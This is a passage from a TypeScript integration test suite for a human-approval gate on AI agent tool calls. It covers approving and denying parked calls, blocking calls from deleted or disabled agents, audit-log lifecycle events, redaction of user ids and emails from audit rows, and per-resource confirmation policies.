      await listApprovals(new NextRequest("http://localhost/api/approvals"), {})
    ).json();
    expect(list.approvals).toHaveLength(0);
  });

  it("approve → agent retry consumes the ticket + full audit lifecycle", async () => {
    const blocked = await (await gateCheck(gateReq(gateBody()))).json();
    setSession(user);
    const dec = await decide(decideReq({ decision: "approve" }), ctx(blocked.requestId));
    expect(dec.status).toBe(200);

    const allow = await (await gateCheck(gateReq(gateBody()))).json();
    expect(allow.decision).toBe("allow");
    const [row] = await db
      .select()
      .from(toolApproval)
      .where(eq(toolApproval.id, blocked.requestId));
    expect(row.status).toBe("consumed");

    await flushAfter();
    for (const eventType of [
      "approval.requested",
      "approval.granted",
      "approval.consumed",
    ] as const) {
      expect(
        await db.select().from(auditLog).where(eq(auditLog.eventType, eventType)),
        eventType
      ).toHaveLength(1);
    }
  });

  it("forbids a different user from approving (self-confirm)", async () => {
    const blocked = await (await gateCheck(gateReq(gateBody()))).json();
    const other = await seedUser();
    setSession(other);
    const res = await decide(decideReq({ decision: "approve" }), ctx(blocked.requestId));
    expect(res.status).toBe(403);
  });

  describe("on a member's personal agent while members may not use one", () => {
    beforeEach(async () => {
      await db.update(agents).set({ isPersonal: true }).where(eq(agents.id, agent.id));
    });

    it("refuses an approval — it would resume a run on an agent the admin switched off", async () => {
      const blocked = await (await gateCheck(gateReq(gateBody()))).json();
      await setInstancePolicy({ memberPersonalAgents: false, memberAutomations: true });
      setSession(user);

      const res = await decide(decideReq({ decision: "approve" }), ctx(blocked.requestId));

      expect(res.status).toBe(403);
      expect((await res.json()).code).toBe("personal_agent_disabled");
      const [row] = await db
        .select()
        .from(toolApproval)
        .where(eq(toolApproval.id, blocked.requestId));
      expect(row.status).toBe("pending");
      expect(gatewayRequest).not.toHaveBeenCalled();
    });

    it("still takes a denial — stopping is never what the policy is against", async () => {
      const blocked = await (await gateCheck(gateReq(gateBody()))).json();
      await setInstancePolicy({ memberPersonalAgents: false, memberAutomations: true });
      setSession(user);

      const res = await decide(decideReq({ decision: "deny" }), ctx(blocked.requestId));

      expect(res.status).toBe(200);
    });
  });

  describe("on a soft-deleted agent", () => {
    async function pendingThenDelete() {
      const blocked = await (await gateCheck(gateReq(gateBody()))).json();
      await db.update(agents).set({ deletedAt: new Date() }).where(eq(agents.id, agent.id));
      return blocked.requestId as string;
    }

    it("does not list its pending confirmation card", async () => {
      await pendingThenDelete();
      setSession(user);

      const res = await listApprovals(new NextRequest("http://localhost/api/approvals"), {});

      expect((await res.json()).approvals).toHaveLength(0);
    });

    it("refuses an approval — it would resume a run of an agent that was deleted", async () => {
      const requestId = await pendingThenDelete();
      setSession(user);

      const res = await decide(decideReq({ decision: "approve" }), ctx(requestId));

      expect(res.status).toBe(404);
      const [row] = await db.select().from(toolApproval).where(eq(toolApproval.id, requestId));
      expect(row.status).toBe("pending");
      expect(gatewayRequest).not.toHaveBeenCalled();
    });

    it("still takes a denial: recorded, delivered to the parked call, audited", async () => {
      const blocked = await (
        await gateCheck(gateReq({ ...gateBody(), toolCallId: "call_del" }))
      ).json();
      await linkApproval({ approvalId: "plugin:del", toolCallId: "call_del" });
      await db.update(agents).set({ deletedAt: new Date() }).where(eq(agents.id, agent.id));
      setSession(user);

      const res = await decide(decideReq({ decision: "deny" }), ctx(blocked.requestId));
      await flushAfter();

      expect(res.status).toBe(200);
      const [row] = await db
        .select()
        .from(toolApproval)
        .where(eq(toolApproval.id, blocked.requestId));
      expect(row.status).toBe("denied");
      expect(gatewayRequest).toHaveBeenCalledWith("plugin.approval.resolve", {
        id: "plugin:del",
        decision: "deny",
      });
      const audited = await db
        .select()
        .from(auditLog)
        .where(eq(auditLog.eventType, "approval.denied"));
      expect(audited).toHaveLength(1);
    });

    it("still gates its tool calls: gate-check blocks rather than allows", async () => {
      // `!agent` in gate-check answers allow, so a deletedAt filter there would
      // fail open. The deleted agent's calls must keep being confirmed.
      await db.update(agents).set({ deletedAt: new Date() }).where(eq(agents.id, agent.id));

      const res = await (await gateCheck(gateReq(gateBody()))).json();

      expect(res.decision).toBe("block");
    });

    it("lets the hourly sweep expire and audit its overdue pending request", async () => {
      // Through deleteAgent itself: whatever it does to the row must leave the
      // sweep able to close it and write `approval.expired`.
      const blocked = await (await gateCheck(gateReq(gateBody()))).json();
      const requestId = blocked.requestId as string;
      await deleteAgent(agent.id);
      await db
        .update(toolApproval)
        .set({ expiresAt: new Date(Date.now() - 1000) })
        .where(eq(toolApproval.id, requestId));

      const swept = await sweepApprovals();
      await flushAfter();

      expect(swept.expired).toBe(1);
      const [row] = await db.select().from(toolApproval).where(eq(toolApproval.id, requestId));
      expect(row.status).toBe("expired");
      const audited = await db
        .select()
        .from(auditLog)
        .where(eq(auditLog.eventType, "approval.expired"));
      expect(audited).toHaveLength(1);
    });
  });

  it("returns 404 for an unknown request id", async () => {
    setSession(user);
    const res = await decide(
      decideReq({ decision: "approve" }),
      ctx("00000000-0000-4000-8000-000000000000")
    );
    expect(res.status).toBe(404);
  });

  // #1132. `requireApproval` parks the call inside OpenClaw's hook; flipping the
  // row does nothing to that wait. These four cover the only thing the user
  // actually cares about: did the run continue, and were they told the truth.
  describe("resuming the parked run", () => {
    /** Gate-check, then record the approval OpenClaw broadcast for that call —
     * what `attachPluginApprovalBridge` does on a live gateway. */
    async function blockedAndLinked(approvalId = "plugin:abc") {
      const blocked = await (
        await gateCheck(gateReq({ ...gateBody(), toolCallId: "call_7" }))
      ).json();
      await linkApproval({ approvalId, toolCallId: "call_7" });
      setSession(user);
      return blocked;
    }

    it("resolves the parked call so the tool actually runs", async () => {
      const blocked = await blockedAndLinked();

      const res = await decide(decideReq({ decision: "approve" }), ctx(blocked.requestId));

      expect(gatewayRequest).toHaveBeenCalledWith("plugin.approval.resolve", {
        id: "plugin:abc",
        decision: "allow-once",
      });
      expect(await res.json()).toMatchObject({ ok: true, resumed: true });
    });

    it("denies the parked call rather than leaving it to time out", async () => {
      const blocked = await blockedAndLinked();

      await decide(decideReq({ decision: "deny" }), ctx(blocked.requestId));

      expect(gatewayRequest).toHaveBeenCalledWith("plugin.approval.resolve", {
        id: "plugin:abc",
        decision: "deny",
      });
    });

    // The decision IS persisted, so this is not a 500 — a retry would only
    // 409. But reporting a bare `ok` would tell the user their approval went
    // through while the run stays parked until it times out.
    it("tells the user when the decision could not reach the run", async () => {
      // openclaw-node rejects an error response; it never resolves `ok: false`.
      gatewayRequest.mockRejectedValue(new Error("approval not found"));
      const blocked = await blockedAndLinked();

      const res = await decide(decideReq({ decision: "approve" }), ctx(blocked.requestId));

      expect(res.status).toBe(200);
      const body = await res.json();
      expect(body.resumed).toBe(false);
      expect(body.resumeError).toBe(
        "OpenClaw would not accept this decision, so the agent has not been told."
      );

      // The user's decision still stands — it is the delivery that failed.
      const [row] = await db
        .select()
        .from(toolApproval)
        .where(eq(toolApproval.id, blocked.requestId));
      expect(row.status).toBe("approved");

      // And the audit says the grant did not reach the run, rather than
      // recording a success that never happened.
      await flushAfter();
      const [entry] = await db
        .select()
        .from(auditLog)
        .where(eq(auditLog.eventType, "approval.granted"));
      expect(entry.outcome).toBe("failure");
      expect(entry.detail).toMatchObject({
        resumed: false,
        resumeReason: "refused",
        resumeDetail: "approval not found",
      });
    });

    /**
     * The decision can beat the broadcast, and this is not a hypothetical: the
     * gate writes `approval.requested` inside gate-check, so the card is
     * actionable a full `plugin.approval.request` round trip before Pinchy
     * learns OpenClaw's id. It made the approvals E2E flake — and it was not
     * merely a lost race, because the route flips the row before resolving, so
     * a broadcast arriving after that found a row that was no longer `pending`
     * and could never link at all. The user got "the agent is no longer waiting
     * for this decision" about a run that was still parked.
     */
    it("waits for the broadcast when the decision gets there first", async () => {
      const blocked = await (
        await gateCheck(gateReq({ ...gateBody(), toolCallId: "call_race" }))
      ).json();
      setSession(user);
      // The broadcast lands mid-decision, exactly as it does on a loaded runner.
      setTimeout(() => {
        void linkApproval({ approvalId: "plugin:raced", toolCallId: "call_race" });
      }, 80);

      const res = await decide(decideReq({ decision: "approve" }), ctx(blocked.requestId));

      expect(gatewayRequest).toHaveBeenCalledWith("plugin.approval.resolve", {
        id: "plugin:raced",
        decision: "allow-once",
      });
      expect(await res.json()).toMatchObject({ resumed: true });
    });

    it("does not call the gateway when no run is parked on that call", async () => {
      // No approval id on the row: the gate refused without suspending, the
      // approval already timed out, or the row predates #1132.
      const blocked = await (await gateCheck(gateReq(gateBody()))).json();
      setSession(user);

      const res = await decide(decideReq({ decision: "approve" }), ctx(blocked.requestId));

      expect(gatewayRequest).not.toHaveBeenCalled();
      expect(await res.json()).toMatchObject({ resumed: false });
    });
  });

  it("deny records the reason and keeps the agent's retry blocked", async () => {
    const blocked = await (await gateCheck(gateReq(gateBody()))).json();
    setSession(user);
    await decide(decideReq({ decision: "deny", reason: "wrong record" }), ctx(blocked.requestId));

    const [row] = await db
      .select()
      .from(toolApproval)
      .where(eq(toolApproval.id, blocked.requestId));
    expect(row.status).toBe("denied");
    expect(row.decisionReason).toBe("wrong record");

    const retry = await (await gateCheck(gateReq(gateBody()))).json();
    expect(retry.decision).toBe("block");
  });

  // `detail` is stored verbatim in an immutable, HMAC-chained row that GDPR
  // crypto-erasure cannot rewrite; only the `actorId` column is pseudonymized
  // (#824). So no approval row may carry the person's raw users.id — not as the
  // requester, not as the approver — and an address typed into a denial's
  // free-text reason is scrubbed before it is written.
  describe("the user's raw id never reaches an approval audit row (#1273)", () => {
    async function approvalRows() {
      await flushAfter();
      return db.select().from(auditLog).where(like(auditLog.eventType, "approval.%"));
    }
    function expectNoRawUserId(rows: Awaited<ReturnType<typeof approvalRows>>) {
      expect(rows.length).toBeGreaterThan(0);
      for (const row of rows) {
        expect(JSON.stringify(row.detail), row.eventType).not.toContain(user.id);
        expect((row.detail as { requester?: unknown }).requester, row.eventType).toEqual({
          name: "U",
        });
      }
    }

    it("on a request, its approval and the consumed grant", async () => {
      const blocked = await (await gateCheck(gateReq(gateBody()))).json();
      // A session name distinct from the DB name, so the test can tell which
      // source each snapshot was taken from.
      setSession(user, "Session U");
      await decide(decideReq({ decision: "approve" }), ctx(blocked.requestId));
      await gateCheck(gateReq(gateBody()));

      const rows = await approvalRows();
      expect(rows.map((r) => r.eventType).sort()).toEqual([
        "approval.consumed",
        "approval.granted",
        "approval.requested",
      ]);
      expectNoRawUserId(rows);
      const granted = rows.find((r) => r.eventType === "approval.granted")!;
      expect((granted.detail as { approver?: unknown }).approver).toEqual({ name: "Session U" });
      // The approver is still identifiable: as the row's actor, pseudonymized
      // on write — so not the raw id there either.
      expect(granted.actorType).toBe("user");
      expect(granted.actorId).not.toBe(user.id);
    });

    it("on a denial, with an address in its reason scrubbed", async () => {
      const blocked = await (await gateCheck(gateReq(gateBody()))).json();
      setSession(user);
      await decide(
        decideReq({ decision: "deny", reason: "wrong partner, ask jane.doe@example.com" }),
        ctx(blocked.requestId)
      );

      const rows = await approvalRows();
      expectNoRawUserId(rows);
      const denied = rows.find((r) => r.eventType === "approval.denied")!;
      expect((denied.detail as { reason?: unknown }).reason).toBe(
        "wrong partner, ask <email-redacted>"
      );
      expect(JSON.stringify(denied.detail)).not.toContain("jane.doe");
    });

    it("on a resolution the runtime reports", async () => {
      await gateCheck(gateReq({ ...gateBody(), toolCallId: "call_9" }));
      await reportResolution(
        new NextRequest("http://localhost/api/internal/approvals/resolution", {
          method: "POST",
          headers: { "content-type": "application/json", Authorization: `Bearer ${GW}` },
          body: JSON.stringify({ toolCallId: "call_9", decision: "timeout" }),
        })
      );

      const rows = await approvalRows();
      expect(rows.map((r) => r.eventType).sort()).toEqual([
        "approval.expired",
        "approval.requested",
      ]);
      expectNoRawUserId(rows);
    });

    it("on a refused call", async () => {
      agent = await seedAgent(user.id, ["pinchy_write"]);
      await gateCheck(
        gateReq(
          gateBody({
            toolName: "pinchy_write",
            params: { path: "/data/out/a.md", content: "x".repeat(250_000) },
          })
        )
      );

      const rows = await approvalRows();
      expect(rows.map((r) => r.eventType)).toEqual(["approval.refused"]);
      expectNoRawUserId(rows);
    });
  });

  // #1132. `onResolution` is the runtime reporting what it DID. It is the only
  // channel for the outcomes nobody clicks — and, since an approved call
  // resumes inside the hook and never passes the gate again, the only thing
  // that can still record a grant as spent.
  describe("resolution reporting", () => {
    function resolutionReq(body: object, token: string | null = GW) {
      return new NextRequest("http://localhost/api/internal/approvals/resolution", {
        method: "POST",
        headers: {
          "content-type": "application/json",
          ...(token ? { Authorization: `Bearer ${token}` } : {}),
        },
        body: JSON.stringify(body),
      });
    }

    it("rejects a report without the gateway token", async () => {
      const res = await reportResolution(
        resolutionReq({ toolCallId: "c", decision: "deny" }, null)
      );
      expect(res.status).toBe(401);
    });

    it("records an allowed call as a spent grant", async () => {
      const blocked = await (
        await gateCheck(gateReq({ ...gateBody(), toolCallId: "call_7" }))
      ).json();
      setSession(user);
      await decide(decideReq({ decision: "approve" }), ctx(blocked.requestId));

      const res = await reportResolution(
        resolutionReq({ toolCallId: "call_7", decision: "allow-once" })
      );

      expect(res.status).toBe(200);
      const [row] = await db
        .select()
        .from(toolApproval)
        .where(eq(toolApproval.id, blocked.requestId));
      expect(row.status).toBe("consumed");

      await flushAfter();
      const consumed = await db
        .select()
        .from(auditLog)
        .where(eq(auditLog.eventType, "approval.consumed"));
      expect(consumed).toHaveLength(1);
      expect(consumed[0].detail).toMatchObject({ resolution: "allow-once" });
    });

    it("closes out a confirmation the run stopped waiting for", async () => {
      const blocked = await (
        await gateCheck(gateReq({ ...gateBody(), toolCallId: "call_7" }))
      ).json();

      await reportResolution(resolutionReq({ toolCallId: "call_7", decision: "timeout" }));

      const [row] = await db
        .select()
        .from(toolApproval)
        .where(eq(toolApproval.id, blocked.requestId));
      expect(row.status).toBe("expired");
      await flushAfter();
      expect(
        await db.select().from(auditLog).where(eq(auditLog.eventType, "approval.expired"))
      ).toHaveLength(1);
    });

    // The decision route already flipped and audited this one. A second audit
    // row for the same act would double-count in the trail.
    it("writes nothing when the user's own decision already settled it", async () => {
      const blocked = await (
        await gateCheck(gateReq({ ...gateBody(), toolCallId: "call_7" }))
      ).json();
      setSession(user);
      await decide(decideReq({ decision: "deny" }), ctx(blocked.requestId));
      await flushAfter();

      await reportResolution(resolutionReq({ toolCallId: "call_7", decision: "deny" }));
      await flushAfter();

      expect(
        await db.select().from(auditLog).where(eq(auditLog.eventType, "approval.denied"))
      ).toHaveLength(1);
    });

    // A tool call id is only as unique as the model provider makes it — several
    // self-hosted OpenAI-compatible servers number them per response — so the
    // gate reports the session alongside it. This is the wiring (schema field,
    // route destructuring, service argument) that the service test sees only
    // half of: drop it anywhere along the way and the report silently widens
    // back to "any row with this call id".
    it("settles only the session the runtime reported on", async () => {
      const mine = await (await gateCheck(gateReq({ ...gateBody(), toolCallId: "call_0" }))).json();
      const theirs = await (
        await gateCheck(
          gateReq({
            ...gateBody(),
            sessionKey: `${sessionKey()}:other-chat`,
            toolCallId: "call_0",
          })
        )
      ).json();
      expect(theirs.requestId).not.toBe(mine.requestId);

      await reportResolution(
        resolutionReq({ toolCallId: "call_0", sessionKey: sessionKey(), decision: "timeout" })
      );

      const rows = await db.select().from(toolApproval);
      const byId = Object.fromEntries(rows.map((r) => [r.id, r.status]));
      expect(byId[mine.requestId]).toBe("expired");
      expect(byId[theirs.requestId]).toBe("pending");
    });

    // The same approval machinery carries OpenClaw's own requests (skill
    // workshop, exec). Those name calls Pinchy never opened a row for, so this
    // is the ordinary case rather than an error.
    it("accepts a report for a call nobody was waiting on", async () => {
      const res = await reportResolution(
        resolutionReq({ toolCallId: "call_not_ours", decision: "allow-once" })
      );
      expect(res.status).toBe(200);
      await flushAfter();
      expect(await db.select().from(auditLog)).toHaveLength(0);
    });
  });

  /**
   * #1133: the policy resolves per resource, not only per tool. These run at
   * route level because that is where the three pieces meet — the stored
   * config, the model read out of the call, and the resolution rule. Each unit
   * test sees only one of them.
   *
   * Note that every OTHER test in this file seeds `confirmTools`, the pre-#1133
   * shape. That is deliberate and is the migration evidence agent-rules/testing.md § "Test
   * Migrations Against Pre-Existing Data" asks for: the suite proves an agent
   * configured before the switch still gets gated by the new code, using the
   * new code's own route.
   */
  describe("per-resource policy", () => {
    async function seedWithConfirm(confirm: Record<string, "confirm" | "allow">) {
      const [a] = await db
        .insert(agents)
        .values({
          name: "Per-model",
          model: "anthropic/claude-haiku-4-5-20251001",
          greetingMessage: "Hi",
          ownerId: user.id,
          pluginConfig: { "pinchy-approvals": { confirm } },
        })
        .returning();
      return a;
    }
    const check = (agentId: string, toolName: string, params: object) =>
      gateCheck(
        gateReq({
          agentId,
          sessionKey: `agent:${agentId}:direct:${user.id}`,
          toolName,
          params,
        })
      ).then((r) => r.json());

    it("exempts one model from a tool that is otherwise gated", async () => {
      const a = await seedWithConfirm({
        odoo_delete: "confirm",
        "odoo_delete:note.note": "allow",
      });
      expect((await check(a.id, "odoo_delete", { model: "note.note", ids: [1] })).decision).toBe(
        "allow"
      );
      expect((await check(a.id, "odoo_delete", { model: "account.move", ids: [1] })).decision).toBe(
        "block"
      );
    });

    // The rule that keeps a per-model grid from becoming an allowlist: a model
    // nobody has ticked inherits the tool setting. If it defaulted to allow, a
    // model added after the admin configured the agent would arrive ungated.
    it("gates a model the admin never ticked, because it inherits the tool", async () => {
      const a = await seedWithConfirm({
        odoo_delete: "confirm",
        "odoo_delete:note.note": "allow",
      });
      const res = await check(a.id, "odoo_delete", { model: "a.model.nobody.ticked", ids: [1] });
      expect(res.decision).toBe("block");
    });

    it("gates a single model while leaving the tool itself open", async () => {
      const a = await seedWithConfirm({ "odoo_write:account.move": "confirm" });
      expect((await check(a.id, "odoo_write", { model: "res.partner", values: {} })).decision).toBe(
        "allow"
      );
      expect(
        (await check(a.id, "odoo_write", { model: "account.move", values: {} })).decision
      ).toBe("block");
    });

    // Without the model on the card, "Delete a record in Odoo" is not a
    // decision anyone can make — which would make the whole setting pointless
    // for the person it exists to inform.
    it("names the resource on the card the person reads", async () => {
      const a = await seedWithConfirm({ odoo_delete: "confirm" });
      const res = await check(a.id, "odoo_delete", { model: "account.move", ids: [1] });
      expect(res.decision).toBe("block");
      expect(res.approval.title).toContain("account.move");
    });
  });
});
